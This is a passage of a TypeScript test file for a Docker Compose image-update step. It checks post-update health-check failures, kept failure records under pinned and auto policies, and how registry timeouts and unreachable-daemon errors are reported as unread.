      const f = fake({ running: { web: [NEW], db: [OLD] }, config: { web: { build: { context: "." } } }, checks: () => ({ rc: 0, out: "503" }) });
      const { res } = await step(f, http(), { store });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED: service web still runs ${NEW}, which failed its check: http status 503`]);
    });
  });
  describe("post-update check: review round 4", () => {
    const HEALTH = "http://localhost:8080/health";
    const http = (o: { rollback?: boolean } = {}): Record<string, ServiceConfig> => ({
      web: { policy: "auto", check: { kind: "http", url: HEALTH, status: 200, timeoutMs: 2000 }, rollback: o.rollback ?? true },
    });
    const oldOnly = (_l: string, runs: string | undefined) => ({ rc: 0, out: runs === OLD ? "200" : "503" });
    const kept = (image: string, o: Partial<FailedCheck> = {}): FailedCheck => ({ was: OLD, pulled: NEW, image, replicas: 1, check: "failed: http status 503", ...o });
    test("a kept failure on the old image is checked again when the service now runs the pulled one", async () => {
      // Fails on: the clear in composeStep (compose-local.ts): any image but the kept one cleared it, and the run read up to date.
      const store = memStore({ web: kept(OLD) });
      const { res } = await step(fake({ running: { web: [NEW], db: [OLD] }, checks: oldOnly }), http(), { store });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED: service web still runs ${NEW}, which failed its check: http status 503`]);
    });
    test("a kept service that is no longer in the compose project stays FAILED, and the part names how to clear it", async () => {
      // Fails on: the not-in-project branch in composeStep (compose-local.ts): it went on before the kept read, rc 0; with no clear instruction in the part the entry has no named way out.
      const store = memStore({ web: kept(NEW) });
      const { res } = await step(fake({ config: { db: { image: B } } }), http(), { store });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED: service web failed its check on ${NEW} and is not in the compose project; ${CLEAR("web")}`]);
      expect(store.data.web).toEqual(kept(NEW));
    });
    test("a listed service missing from this run's compose config never clears its kept failure (an empty project, whatever the policy)", async () => {
      // Fails on: any delete of a kept entry in the not-in-project branch of composeStep (compose-local.ts): an inactive profile or a config with no services dropped the entry and the run read rc 0 while the service still ran the failed image.
      const check = { kind: "http" as const, url: HEALTH, status: 200, timeoutMs: 2000 };
      const cases: [string, Record<string, ServiceConfig>, boolean][] = [
        ["pinned", { web: { policy: "pinned", pin: NEW } }, true],
        ["auto with a check", { web: { policy: "auto", check, rollback: false } }, true],
        ["auto with no check", { web: { policy: "auto" } }, true],
      ];
      for (const [why, services, reported] of cases) {
        const store = memStore({ web: kept(NEW) });
        const { res } = await step(fake({ config: {}, running: { web: [NEW] } }), services, { store, dryRun: true });
        expect(res?.failed, why).toEqual(reported ? ["web"] : []);
        expect(res?.parts.some((p) => p.includes("cleared") || p.includes("deleted")), why).toBe(false);
        expect(store.data.web, why).toEqual(kept(NEW));
        const live = memStore({ web: kept(NEW) });
        await step(fake({ config: {}, running: { web: [NEW] } }), services, { store: live });
        expect(live.data.web, why).toEqual(kept(NEW));
      }
    });
    test("a kept service now pinned on a kept image stays FAILED; pinned to another image, the entry clears", async () => {
      // Fails on: the PINNED branch in composeStep (compose-local.ts): it went on before the kept read, rc 0.
      const store = memStore({ web: kept(NEW) });
      const { res } = await step(fake({ running: { web: [NEW], db: [OLD] } }), { web: { policy: "pinned", pin: NEW } }, { store });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED: service web failed its check on ${NEW} and is pinned to an image it failed on`]);
      const r2 = await step(fake({ running: { web: [OTHER], db: [OLD] } }), { web: { policy: "pinned", pin: OTHER } }, { store });
      expect(r2.res?.failed).toEqual([]);
      expect(store.data).toEqual({});
    });
  });
  describe("post-update check: review round 5", () => {
    const HEALTH = "http://localhost:8080/health";
    const http = (o: { rollback?: boolean } = {}): Record<string, ServiceConfig> => ({
      web: { policy: "auto", check: { kind: "http", url: HEALTH, status: 200, timeoutMs: 2000 }, rollback: o.rollback ?? true },
    });
    const oldOnly = (_l: string, runs: string | undefined) => ({ rc: 0, out: runs === OLD ? "200" : "503" });
    const kept = (image: string, o: Partial<FailedCheck> = {}): FailedCheck => ({ was: OLD, pulled: NEW, image, replicas: 1, check: "failed: http status 503", ...o });
    const FOURTH = id("d");
    test("a kept service now pinned with no container stays FAILED, and back on auto it is checked again", async () => {
      // Fails on: the pinned clear in composeStep (compose-local.ts): onKept is false on an empty set, so the entry was deleted at rc 0.
      const store = memStore({ web: kept(NEW) });
      const { res } = await step(fake({ running: { web: [], db: [OLD] } }), { web: { policy: "pinned" } }, { store });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED: service web failed its check on ${NEW} and is pinned, now runs no container`]);
      expect(store.data.web).toEqual(kept(NEW));
      const r2 = await step(fake({ running: { web: [NEW], db: [OLD] }, checks: oldOnly }), http(), { store });
      expect(r2.res?.parts).toEqual([`FAILED: service web still runs ${NEW}, which failed its check: http status 503`]);
    });
    test("a kept service now pinned on mixed images, neither of them kept, stays FAILED", async () => {
      // Fails on: the pinned clear in composeStep (compose-local.ts): mixed images with no kept id cleared the entry.
      const store = memStore({ web: kept(NEW) });
      const { res } = await step(fake({ running: { web: [OTHER, FOURTH], db: [OLD] } }), { web: { policy: "pinned" } }, { store });
      expect(res?.failed).toEqual(["web"]);
      expect(res?.parts).toEqual([`FAILED: service web failed its check on ${NEW} and is pinned, now runs ${OTHER}, ${FOURTH}`]);
      expect(store.data.web).toEqual(kept(NEW));
    });
  });
  test("no compose, or a read that times out: one flagged skip, nothing changed", async () => {
    expect((await step(fake({ compose: 1 }), { web: { policy: "auto" } })).res?.parts).toEqual(["flag: compose services not checked, no compose"]);
    const f = fake({ timeout: "docker compose ps" });
    expect((await step(f, { web: { policy: "auto" } })).res?.parts).toEqual(["flag: compose services not checked, docker compose ps timed out"]);
    expect(changes(f.calls)).toEqual([]);
  });
});

describe("what an outage looks like to --skip-if-ok-today (OUP-906)", () => {
  const web: Record<string, ServiceConfig> = { web: { policy: "auto" } };
  test("a digest or a pull that got no answer is unread; a reviewed hold is not", async () => {
    for (const err of ["Head https://registry.test/v2/: dial tcp: i/o timeout", "dial tcp: lookup registry.test: no such host", "read: connection reset by peer", "net/http: TLS handshake timeout", "unexpected EOF", "429 Too Many Requests", "unexpected status: 503 Service Unavailable"]) {
      expect([err, (await step(fake({ digestRc: 1, digestErr: err }), web)).res?.unread]).toEqual([err, true]);
      expect([err, (await step(fake({ pull: 1, pullErr: err }), web)).res?.unread]).toEqual([err, true]);
    }
    expect((await step(fake({ digestTimedOut: true }), web)).res?.unread).toBe(true);
    expect((await step(fake(), web)).res?.unread).toBeUndefined();
  });
  test("a registry that answered no, or a host that cannot ask, is not unread", async () => {
    for (const o of [{ digestRc: 1 }, { digestRc: 1, digestErr: "docker.io/team/app:503: not found" }, { digestRc: 1, digestErr: "registry.test/team/tls-proxy:1.0: not found" }, { pull: 1 }, { noBuildx: true }, { compose: 1 }, { psErr: "daemon error" }]) {
      expect([o, (await step(fake(o), web)).res?.unread]).toEqual([o, undefined]);
    }
  });
  test("a daemon that could not be reached while the step was reading is unread", async () => {
    // Both texts as docker CLI 29 prints them for a daemon that is down: no socket, and a socket nobody listens on.
    for (const err of ["failed to connect to the docker API at unix:///var/run/docker.sock; check if the path is correct and if the daemon is running: dial unix /var/run/docker.sock: connect: no such file or directory", "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?"]) {
      expect([err, (await step(fake({ psErr: err }), web)).res?.unread]).toEqual([err, true]);
    }
    expect((await step(fake({ timeout: "docker compose ps" }), web)).res?.unread).toBe(true);
  });
});
